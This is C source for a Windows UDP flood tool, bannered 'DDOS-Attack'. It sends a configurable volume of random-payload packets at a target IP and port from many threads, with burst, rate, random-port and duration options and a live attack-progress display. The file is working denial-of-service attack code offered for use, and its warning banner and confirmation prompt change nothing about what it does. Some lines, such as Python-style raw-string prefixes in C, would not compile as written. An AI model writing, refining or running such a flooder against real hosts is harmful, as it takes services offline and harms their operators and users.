#define _CRT_SECURE_NO_WARNINGS

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0600
#endif

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <limits.h>
#include <errno.h>
#include <io.h>
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <process.h>
#include <stdbool.h>

#pragma comment(lib, "ws2_32.lib")

// ======================== 常量 ========================
#define MAX_BURST_SIZE 256          // 防止栈溢出
#define MAX_THREADS 1024            // 防止创建海量线程
#define MAX_RATE_LIMIT 3600.0       // 速率上限（秒）
#define STAT_FLUSH_INTERVAL 32      // 每 N 包上报一次（比 burst 更细）
#define MAX_GB 1048576.0            // 1 PB，超过直接拒绝

// ======================== 配置结构 ========================
typedef struct {
    char *target_ip;
    int target_port;
    long long total_packets;
    int packet_size;
    int num_threads;
    int burst_size;
    double rate_limit;
    int duration;
    int src_port_base;
    bool random_target_port;
    bool no_prealloc;
    char *log_file;
    bool no_interactive;
    int max_retries;
} Config;

static Config g_config;

// ======================== 共享统计（原子操作） ========================
// 注意：使用 Interlocked 系列，必须 64 位对齐
static volatile LONG64 total_sent = 0;
static volatile LONG64 total_bytes = 0;
static volatile LONG64 total_dropped = 0;

// 停止标志用 LONG + Interlocked，保证多线程可见性
static volatile LONG stop_flag = 0;

#define SET_STOP()      InterlockedExchange(&stop_flag, 1)
#define IS_STOPPED()    (InterlockedCompareExchange(&stop_flag, 0, 0) != 0)
#define GET_SENT()      InterlockedCompareExchange64(&total_sent, 0, 0)
#define GET_BYTES()     InterlockedCompareExchange64(&total_bytes, 0, 0)
#define GET_DROPPED()   InterlockedCompareExchange64(&total_dropped, 0, 0)

// ======================== 预分配地址 ========================
static struct sockaddr_in *port_addrs = NULL;

// ======================== 日志 ========================
static FILE *log_fp = NULL;

// 修复：两次 va_start 必须各自 va_end
static void log_msg(const char *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    vprintf(fmt, args);
    va_end(args);

    if (log_fp) {
        va_list args2;
        va_start(args2, fmt);
        vfprintf(log_fp, fmt, args2);
        va_end(args2);
        fflush(log_fp);
    }
}

// ======================== Ctrl+C 处理器 ========================
static BOOL WINAPI console_ctrl_handler(DWORD ctrl_type) {
    if (ctrl_type == CTRL_C_EVENT || ctrl_type == CTRL_BREAK_EVENT) {
        SET_STOP();
        log_msg("\n[!] 收到 Ctrl+C，正在停止...\n");
        return TRUE;
    }
    return FALSE;
}

// ======================== 清屏 ========================
static void clear_screen(void) {
    system("cls");
}

// ======================== 横幅 ========================
static void show_banner(void) {
    clear_screen();
    printf("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu\n");
    printf("M       MMM M       MMM MMM     MMM MM       MM   Sucodesu\n");
    printf("M  MMMM   M M  MMMM   M M   MMM   M M  MMMMM  M   Sucodesu\n");
    printf("M  MMMMM  M M  MMMMM  M M  MMMMM  M M        MM   Sucodesu\n");
    printf("M  MMMMM  M M  MMMMM  M M  MMMMM  M MMMMMMM   M   Sucodesu\n");
    printf("M  MMMM   M M  MMMM   M M   MMM   M M   MMM   M   Sucodesu\n");
    printf("M        MM M        MM MMM     MMM MM       MM   Sucodesu\n");
    printf("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu\n");
    printf("\n");
    printf("======================= 警告 ========================\n");
    printf("你正在跨越法律和道德的边界。请立即退出，或等待 3 秒后启动。\n");
    printf("====================================================\n");
    Sleep(1000);
    for (int i = 3; i > 0; i--) {
        printf("%d\n", i);
        Sleep(1000);
    }
    printf("启动中...\n");
    Sleep(500);

    clear_screen();
    int ret = system("figlet DDOS-Attack 2>nul");
    if (ret != 0) {
        printf(r" ____  ____   ___  ____          _   _   _             _     \n");
        printf(r"|  _ \|  _ \ / _ \/ ___|        / \ | |_| |_ __ _  ___| | __ \n");
        printf(r"| | | | | | | | | \___ \ _____ / _ \| __| __/ _` |/ __| |/ / \n");
        printf(r"| |_| | |_| | |_| |___) |_____/ ___ \ |_| || (_| | (__|   <  \n");
        printf(r"|____/|____/ \___/|____/     /_/   \_\__|\__\__,_|\___|_|\_\ \n");
    }
    printf("作者  : Su-StackTrace\n");
    printf("GitHub: https://github.com/BC-809/DDoS-Attack_t3g85hxb670.git\n\n");
}

// ======================== 用法 ========================
static void print_usage(const char *prog) {
    fprintf(stderr,
        "用法: %s -t <目标IP> -p <端口> -g <GB> [选项]\n"
        "  -t, --target        目标 IP 地址\n"
        "  -p, --port          目标 UDP 端口\n"
        "  -g, --gb            总流量（GB）\n"
        "  -P, --processes     线程数（默认 4，最大 %d）\n"
        "  -T  --threads       同 -P\n"
        "  -b, --burst         每突发包数（最大 %d，默认 50）\n"
        "  -r, --rate          速率限制（每突发秒数，默认 0，最大 %.0f）\n"
        "  -d, --duration      攻击持续时间（秒，0 表示直到发完）\n"
        "  -s, --src-port      源端口基数（每个线程偏移）\n"
        "      --size          包大小（字节，64-65507，默认 1490）\n"
        "      --random-port   每个包随机目标端口\n"
        "      --no-prealloc   禁用预分配（节省内存，性能略降）\n"
        "      --log           日志文件路径\n"
        "      --no-interactive跳过确认\n"
        "      --max-retries   最大重试次数（默认 3）\n"
        "  -h, --help          显示本帮助\n",
        prog, MAX_THREADS, MAX_BURST_SIZE, MAX_RATE_LIMIT);
    exit(1);
}

// ======================== 严格数值解析 ========================
static bool parse_int(const char *s, long long minv, long long maxv, long long *out) {
    if (!s || !*s) return false;
    errno = 0;
    char *end = NULL;
    long long v = strtoll(s, &end, 10);
    if (errno == ERANGE) return false;
    if (end == s || *end != '\0') return false;
    if (v < minv || v > maxv) return false;
    *out = v;
    return true;
}

static bool parse_double(const char *s, double minv, double maxv, double *out) {
    if (!s || !*s) return false;
    errno = 0;
    char *end = NULL;
    double v = strtod(s, &end);
    if (errno == ERANGE) return false;
    if (end == s || *end != '\0') return false;
    if (v < minv || v > maxv) return false;
    *out = v;
    return true;
}

// ======================== 参数解析 ========================
static void parse_args(int argc, char **argv) {
    g_config.target_ip = NULL;
    g_config.target_port = 0;
    g_config.total_packets = 0;
    g_config.packet_size = 1490;
    g_config.num_threads = 4;
    g_config.burst_size = 50;
    g_config.rate_limit = 0.0;
    g_config.duration = 0;
    g_config.src_port_base = -1;
    g_config.random_target_port = false;
    g_config.no_prealloc = false;
    g_config.log_file = NULL;
    g_config.no_interactive = false;
    g_config.max_retries = 3;

    double gb = 0.0;
    long long ll_tmp = 0;

    for (int i = 1; i < argc; i++) {
        char *arg = argv[i];

        if (strcmp(arg, "-h") == 0 || strcmp(arg, "--help") == 0) {
            print_usage(argv[0]);
        }
        else if (strcmp(arg, "-t") == 0 || strcmp(arg, "--target") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-t 缺少参数\n"); exit(1); }
            free(g_config.target_ip);
            g_config.target_ip = _strdup(argv[++i]);
            if (!g_config.target_ip) { fprintf(stderr, "内存分配失败\n"); exit(1); }
        }
        else if (strcmp(arg, "-p") == 0 || strcmp(arg, "--port") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-p 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 1, 65535, &ll_tmp)) {
                fprintf(stderr, "-p 端口必须为 1-65535，实际: %s\n", argv[i]);
                exit(1);
            }
            g_config.target_port = (int)ll_tmp;
        }
        else if (strcmp(arg, "-g") == 0 || strcmp(arg, "--gb") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-g 缺少参数\n"); exit(1); }
            if (!parse_double(argv[++i], 0.000001, MAX_GB, &gb)) {
                fprintf(stderr, "-g 流量必须为 0.000001 - %.0f GB，实际: %s\n", MAX_GB, argv[i]);
                exit(1);
            }
        }
        else if (strcmp(arg, "-P") == 0 || strcmp(arg, "--processes") == 0 ||
                 strcmp(arg, "-T") == 0 || strcmp(arg, "--threads") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "%s 缺少参数\n", arg); exit(1); }
            if (!parse_int(argv[++i], 1, MAX_THREADS, &ll_tmp)) {
                fprintf(stderr, "%s 线程数必须为 1-%d，实际: %s\n", arg, MAX_THREADS, argv[i]);
                exit(1);
            }
            g_config.num_threads = (int)ll_tmp;
        }
        else if (strcmp(arg, "-b") == 0 || strcmp(arg, "--burst") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-b 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 1, MAX_BURST_SIZE, &ll_tmp)) {
                fprintf(stderr, "-b 突发大小必须为 1-%d，实际: %s\n", MAX_BURST_SIZE, argv[i]);
                exit(1);
            }
            g_config.burst_size = (int)ll_tmp;
        }
        else if (strcmp(arg, "-r") == 0 || strcmp(arg, "--rate") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-r 缺少参数\n"); exit(1); }
            if (!parse_double(argv[++i], 0.0, MAX_RATE_LIMIT, &g_config.rate_limit)) {
                fprintf(stderr, "-r 速率必须为 0-%.0f 秒，实际: %s\n", MAX_RATE_LIMIT, argv[i]);
                exit(1);
            }
        }
        else if (strcmp(arg, "-d") == 0 || strcmp(arg, "--duration") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-d 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 0, 86400 * 7, &ll_tmp)) {
                fprintf(stderr, "-d 持续时间必须为 0-604800 秒，实际: %s\n", argv[i]);
                exit(1);
            }
            g_config.duration = (int)ll_tmp;
        }
        else if (strcmp(arg, "-s") == 0 || strcmp(arg, "--src-port") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-s 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], -1, 65535, &ll_tmp)) {
                fprintf(stderr, "-s 源端口必须为 -1 或 1-65535，实际: %s\n", argv[i]);
                exit(1);
            }
            if (ll_tmp == 0) {
                fprintf(stderr, "-s 源端口不能为 0\n");
                exit(1);
            }
            g_config.src_port_base = (int)ll_tmp;
        }
        else if (strcmp(arg, "--size") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "--size 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 64, 65507, &ll_tmp)) {
                fprintf(stderr, "--size 包大小必须为 64-65507，实际: %s\n", argv[i]);
                exit(1);
            }
            g_config.packet_size = (int)ll_tmp;
        }
        else if (strcmp(arg, "--random-port") == 0) {
            g_config.random_target_port = true;
        }
        else if (strcmp(arg, "--no-prealloc") == 0) {
            g_config.no_prealloc = true;
        }
        else if (strcmp(arg, "--log") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "--log 缺少参数\n"); exit(1); }
            free(g_config.log_file);
            g_config.log_file = _strdup(argv[++i]);
            if (!g_config.log_file) { fprintf(stderr, "内存分配失败\n"); exit(1); }
        }
        else if (strcmp(arg, "--no-interactive") == 0) {
            g_config.no_interactive = true;
        }
        else if (strcmp(arg, "--max-retries") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "--max-retries 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 0, 1000, &ll_tmp)) {
                fprintf(stderr, "--max-retries 必须为 0-1000，实际: %s\n", argv[i]);
                exit(1);
            }
            g_config.max_retries = (int)ll_tmp;
        }
        else {
            fprintf(stderr, "未知参数: %s\n", arg);
            print_usage(argv[0]);
        }
    }

    if (!g_config.target_ip || g_config.target_port == 0 || gb <= 0.0) {
        fprintf(stderr, "缺少必需的参数（-t, -p, -g）。\n");
        print_usage(argv[0]);
    }

    // 溢出安全的总包数计算
    // gb 最大 1048576，packet_size 最小 64，结果最大约 1.7e13，远小于 LLONG_MAX
    double total_bytes_d = gb * 1024.0 * 1024.0 * 1024.0;
    double total_packets_d = total_bytes_d / (double)g_config.packet_size;
    if (total_packets_d < 1.0 || total_packets_d > 9.0e15) {
        fprintf(stderr, "流量换算后包数超出合理范围: %.0f\n", total_packets_d);
        exit(1);
    }
    g_config.total_packets = (long long)total_packets_d;
}

// ======================== 增量统计封装（消除重复代码） ========================
typedef struct {
    long long sent;
    long long bytes;
    long long dropped;
    long long last_sent;
    long long last_bytes;
    long long last_dropped;
    long long last_flush;   // 上次 flush 时的已发送包数
} LocalStats;

static void stats_init(LocalStats *s) {
    memset(s, 0, sizeof(*s));
}

// 每包发送成功后调用；达到阈值时批量 flush
static void stats_after_send(LocalStats *s, int packet_size) {
    s->sent++;
    s->bytes += packet_size;
    if (s->sent - s->last_flush >= STAT_FLUSH_INTERVAL) {
        long long d_sent = s->sent - s->last_sent;
        long long d_bytes = s->bytes - s->last_bytes;
        long long d_dropped = s->dropped - s->last_dropped;
        if (d_sent > 0)    InterlockedAdd64(&total_sent, d_sent);
        if (d_bytes > 0)   InterlockedAdd64(&total_bytes, d_bytes);
        if (d_dropped > 0) InterlockedAdd64(&total_dropped, d_dropped);
        s->last_sent = s->sent;
        s->last_bytes = s->bytes;
        s->last_dropped = s->dropped;
        s->last_flush = s->sent;
    }
}

static void stats_after_drop(LocalStats *s) {
    s->dropped++;
}

// 线程退出前必须调用，把剩余未 flush 的差值补上
static void stats_final_flush(LocalStats *s) {
    long long d_sent = s->sent - s->last_sent;
    long long d_bytes = s->bytes - s->last_bytes;
    long long d_dropped = s->dropped - s->last_dropped;
    if (d_sent > 0)    InterlockedAdd64(&total_sent, d_sent);
    if (d_bytes > 0)   InterlockedAdd64(&total_bytes, d_bytes);
    if (d_dropped > 0) InterlockedAdd64(&total_dropped, d_dropped);
    s->last_sent = s->sent;
    s->last_bytes = s->bytes;
    s->last_dropped = s->dropped;
}

// ======================== 发送（仅对 WSAEWOULDBLOCK 重试） ========================
static bool send_with_retry(SOCKET sockfd, const void *buf, size_t len,
                            const struct sockaddr *dest, socklen_t addrlen,
                            int max_retries) {
    int attempts = 0;
    while (attempts < max_retries) {
        int n = sendto(sockfd, (const char*)buf, (int)len, 0, dest, addrlen);
        if (n > 0) return true;
        if (n == SOCKET_ERROR) {
            int err = WSAGetLastError();
            if (err == WSAEWOULDBLOCK) {
                attempts++;
                Sleep(1);
                continue;
            }
            return false;
        }
        attempts++;
    }
    return false;
}

// ======================== 线程函数 ========================
static unsigned __stdcall sender_thread(void *arg) {
    long thread_id = (long)arg;

    SOCKET sockfd = socket(AF_INET, SOCK_DGRAM, 0);
    if (sockfd == INVALID_SOCKET) {
        log_msg("线程 %ld: socket 创建失败 (%d)\n", thread_id, WSAGetLastError());
        return 1;
    }

    // 关键修复：设为非阻塞，WSAEWOULDBLOCK 重试逻辑才有意义
    u_long nonblocking = 1;
    if (ioctlsocket(sockfd, FIONBIO, &nonblocking) == SOCKET_ERROR) {
        log_msg("线程 %ld: 设置非阻塞失败 (%d)\n", thread_id, WSAGetLastError());
    }

    // 绑定源端口
    if (g_config.src_port_base >= 0) {
        int src_port = g_config.src_port_base + (int)thread_id;
        if (src_port > 65535) {
            log_msg("线程 %ld: 源端口 %d 超出范围，跳过绑定，使用随机端口\n",
                    thread_id, src_port);
        } else {
            struct sockaddr_in src_addr = {0};
            src_addr.sin_family = AF_INET;
            src_addr.sin_port = htons((u_short)src_port);
            src_addr.sin_addr.s_addr = INADDR_ANY;
            if (bind(sockfd, (struct sockaddr*)&src_addr, sizeof(src_addr)) == SOCKET_ERROR) {
                log_msg("线程 %ld: 绑定端口 %d 失败 (%d)，使用随机端口\n",
                        thread_id, src_port, WSAGetLastError());
            }
        }
    }

    // 目标地址
    struct sockaddr_in target_addr = {0};
    target_addr.sin_family = AF_INET;
    target_addr.sin_port = htons((u_short)g_config.target_port);
    inet_pton(AF_INET, g_config.target_ip, &target_addr.sin_addr);

    // 载荷
    unsigned char *payload = (unsigned char*)malloc(g_config.packet_size);
    if (!payload) {
        closesocket(sockfd);
        log_msg("线程 %ld: malloc 失败\n", thread_id);
        return 1;
    }

    // 独立种子（rand_s 返回密码学强度种子，再喂给 rand_r 加速生成）
    unsigned int seed = 0;
    rand_s(&seed);
    seed ^= (unsigned int)GetTickCount() ^ (unsigned int)thread_id;
    for (int i = 0; i < g_config.packet_size; i++) {
        payload[i] = (unsigned char)(rand_r(&seed) & 0xff);
    }

    // 本线程负责的包数
    long long packets_to_send = g_config.total_packets / g_config.num_threads;
    if (thread_id < g_config.total_packets % g_config.num_threads) {
        packets_to_send++;
    }

    LocalStats st;
    stats_init(&st);

    while (!IS_STOPPED() && st.sent < packets_to_send) {
        int to_send = g_config.burst_size;
        if (st.sent + to_send > packets_to_send) {
            to_send = (int)(packets_to_send - st.sent);
        }

        if (g_config.random_target_port) {
            for (int i = 0; i < to_send; i++) {
                if (IS_STOPPED() || st.sent >= packets_to_send) break;
                int port = 1 + (rand_r(&seed) % 65535);
                if (g_config.no_prealloc || port_addrs == NULL) {
                    target_addr.sin_port = htons((u_short)port);
                } else {
                    target_addr = port_addrs[port];
                }
                bool ok = send_with_retry(sockfd, payload, g_config.packet_size,
                                          (struct sockaddr*)&target_addr,
                                          sizeof(target_addr), g_config.max_retries);
                if (ok) {
                    stats_after_send(&st, g_config.packet_size);
                } else {
                    stats_after_drop(&st);
                }
            }
        } else {
            for (int i = 0; i < to_send; i++) {
                if (IS_STOPPED() || st.sent >= packets_to_send) break;
                bool ok = send_with_retry(sockfd, payload, g_config.packet_size,
                                          (struct sockaddr*)&target_addr,
                                          sizeof(target_addr), g_config.max_retries);
                if (ok) {
                    stats_after_send(&st, g_config.packet_size);
                } else {
                    stats_after_drop(&st);
                }
            }
        }

        // 每个 burst 结束都 flush 一次（保证 burst 边界数据不滞后）
        stats_final_flush(&st);

        if (g_config.rate_limit > 0.0) {
            DWORD ms = (DWORD)(g_config.rate_limit * 1000.0);
            if (ms == 0 && g_config.rate_limit > 0.0) ms = 1;
            Sleep(ms);
        }
    }

    stats_final_flush(&st);

    free(payload);
    closesocket(sockfd);
    return 0;
}

// ======================== 主函数 ========================
int main(int argc, char **argv) {
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2,2), &wsa) != 0) {
        fprintf(stderr, "WSAStartup 失败\n");
        return 1;
    }

    parse_args(argc, argv);

    if (g_config.log_file) {
        log_fp = fopen(g_config.log_file, "a");
        if (!log_fp) {
            fprintf(stderr, "警告: 无法打开日志文件 '%s'，继续运行。\n", g_config.log_file);
        } else {
            time_t now = time(NULL);
            fprintf(log_fp, "\n--- 攻击会话开始于 %s", ctime(&now));
            fflush(log_fp);
        }
    }

    SetConsoleCtrlHandler(console_ctrl_handler, TRUE);

    show_banner();

    // IP 校验
    struct sockaddr_in test_addr = {0};
    if (inet_pton(AF_INET, g_config.target_ip, &test_addr.sin_addr) != 1) {
        log_msg("[!] 无效的目标 IP。\n");
        goto cleanup;
    }
    if (g_config.target_port < 1 || g_config.target_port > 65535) {
        log_msg("[!] 端口超出范围。\n");
        goto cleanup;
    }

    // 预分配
    if (g_config.random_target_port && !g_config.no_prealloc) {
        port_addrs = (struct sockaddr_in*)malloc(65536 * sizeof(struct sockaddr_in));
        if (!port_addrs) {
            log_msg("[!] 内存分配失败，将使用非预分配模式。\n");
            g_config.no_prealloc = true;
        } else {
            memset(port_addrs, 0, 65536 * sizeof(struct sockaddr_in));
            for (int i = 1; i <= 65535; i++) {
                port_addrs[i].sin_family = AF_INET;
                port_addrs[i].sin_port = htons((u_short)i);
                port_addrs[i].sin_addr = test_addr.sin_addr;
            }
            log_msg("[>] 随机端口预分配已启用 (65535 个地址)。\n");
        }
    }

    log_msg("\n[>] 攻击摘要:\n");
    log_msg("    目标: %s:%d (UDP)\n", g_config.target_ip, g_config.target_port);
    log_msg("    总包数: %lld\n", g_config.total_packets);
    log_msg("    包大小: %d 字节\n", g_config.packet_size);
    log_msg("    线程数: %d\n", g_config.num_threads);
    if (g_config.src_port_base >= 0)
        log_msg("    源端口基数: %d (每个线程偏移)\n", g_config.src_port_base);
    if (g_config.rate_limit > 0.0)
        log_msg("    速率限制: %.3f 秒/突发\n", g_config.rate_limit);
    if (g_config.duration > 0)
        log_msg("    持续时间: %d 秒\n", g_config.duration);
    if (g_config.random_target_port) {
        log_msg("    随机目标端口: 开启");
        if (port_addrs && !g_config.no_prealloc)
            log_msg(" (使用预分配)\n");
        else
            log_msg(" (无预分配)\n");
    }
    log_msg("    突发大小: %d\n", g_config.burst_size);
    log_msg("    最大重试: %d\n", g_config.max_retries);
    log_msg("    非阻塞 socket: 已启用（WSAEWOULDBLOCK 重试有效）\n");
    log_msg("    sendmmsg: 不支持 (Windows 降级为 sendto)\n");

    // 交互确认（严格匹配 yes）
    if (!g_config.no_interactive) {
        printf("\n[!] 确认攻击 (yes/no): ");
        fflush(stdout);
        char buf[32];
        if (!fgets(buf, sizeof(buf), stdin)) {
            log_msg("[>] 已取消。\n");
            goto cleanup;
        }
        // 去掉尾部换行
        char *nl = strchr(buf, '\n');
        if (nl) *nl = '\0';
        if (strcmp(buf, "yes") != 0) {
            log_msg("[>] 已取消。\n");
            goto cleanup;
        }
    }

    // 线程句柄
    HANDLE *threads = (HANDLE*)malloc(g_config.num_threads * sizeof(HANDLE));
    if (!threads) {
        log_msg("[!] 线程分配失败\n");
        goto cleanup;
    }
    memset(threads, 0, g_config.num_threads * sizeof(HANDLE));

    LARGE_INTEGER freq, start_ts, now_ts;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&start_ts);

    int created = 0;
    for (int i = 0; i < g_config.num_threads; i++) {
        threads[i] = (HANDLE)_beginthreadex(NULL, 0, sender_thread, (void*)(long)i, 0, NULL);
        if (!threads[i]) {
            log_msg("[!] 创建线程 %d 失败\n", i);
            break;
        }
        created++;
    }

    if (created < g_config.num_threads) {
        SET_STOP();
        log_msg("[!] 部分线程创建失败，攻击终止。等待已创建线程退出...\n");
        if (created > 0) {
            WaitForMultipleObjects(created, threads, TRUE, 5000);
        }
        for (int i = 0; i < created; i++) {
            if (threads[i]) CloseHandle(threads[i]);
        }
        free(threads);
        goto cleanup;
    }

    // 进度监控
    // 非 TTY 时用 \n 而不是 \r，避免日志重定向混乱
    int is_tty = _isatty(_fileno(stdout));
    char progress_end = is_tty ? '\r' : '\n';

    while (!IS_STOPPED()) {
        long long sent = GET_SENT();
        if (sent >= g_config.total_packets) break;
        if (g_config.duration > 0) {
            QueryPerformanceCounter(&now_ts);
            double elapsed = (double)(now_ts.QuadPart - start_ts.QuadPart) / freq.QuadPart;
            if (elapsed >= g_config.duration) {
                SET_STOP();
                break;
            }
        }
        if (sent > 0) {
            QueryPerformanceCounter(&now_ts);
            double elapsed = (double)(now_ts.QuadPart - start_ts.QuadPart) / freq.QuadPart;
            if (elapsed < 0.001) elapsed = 0.001;
            double progress = (double)sent / g_config.total_packets * 100.0;
            int bar_len = 30;
            int filled = (int)(bar_len * progress / 100.0);
            if (filled < 0) filled = 0;
            if (filled > bar_len) filled = bar_len;
            char bar[31];
            memset(bar, '=', filled);
            memset(bar + filled, '-', bar_len - filled);
            bar[bar_len] = '\0';
            double eta = (elapsed / (double)sent) * (double)(g_config.total_packets - sent);
            double rate = (double)sent / elapsed;
            double data_gb = (double)GET_BYTES() / (1024.0 * 1024 * 1024);
            long long dropped = GET_DROPPED();
            printf("[%s] %.1f%% | %lld/%lld 包 | %.3f GB | 速率: %.1f pps | 丢弃: %lld | 剩余时间: %.0fs%c",
                   bar, progress, sent, g_config.total_packets, data_gb, rate, dropped, eta,
                   progress_end);
            fflush(stdout);
        }
        Sleep(500);
    }

    SET_STOP();
    if (is_tty) printf("\n");

    WaitForMultipleObjects(g_config.num_threads, threads, TRUE, 5000);
    for (int i = 0; i < g_config.num_threads; i++) {
        if (threads[i]) CloseHandle(threads[i]);
    }
    free(threads);

    QueryPerformanceCounter(&now_ts);
    double elapsed = (double)(now_ts.QuadPart - start_ts.QuadPart) / freq.QuadPart;
    long long final_sent = GET_SENT();
    long long final_bytes = GET_BYTES();
    long long final_dropped = GET_DROPPED();
    log_msg("\n[>] 攻击结束。\n");
    log_msg("    发送包数: %lld\n", final_sent);
    log_msg("    丢弃包数: %lld\n", final_dropped);
    log_msg("    总数据量: %.4f GB\n", (double)final_bytes / (1024.0 * 1024 * 1024));
    log_msg("    耗时: %.2f 秒\n", elapsed);
    if (elapsed > 0.0) {
        log_msg("    平均速率: %.1f pps\n", (double)final_sent / elapsed);
    }

cleanup:
    if (port_addrs) { free(port_addrs); port_addrs = NULL; }
    if (g_config.target_ip) { free(g_config.target_ip); g_config.target_ip = NULL; }
    if (g_config.log_file) { free(g_config.log_file); g_config.log_file = NULL; }
    if (log_fp) { fclose(log_fp); log_fp = NULL; }
    WSACleanup();
    return 0;
}
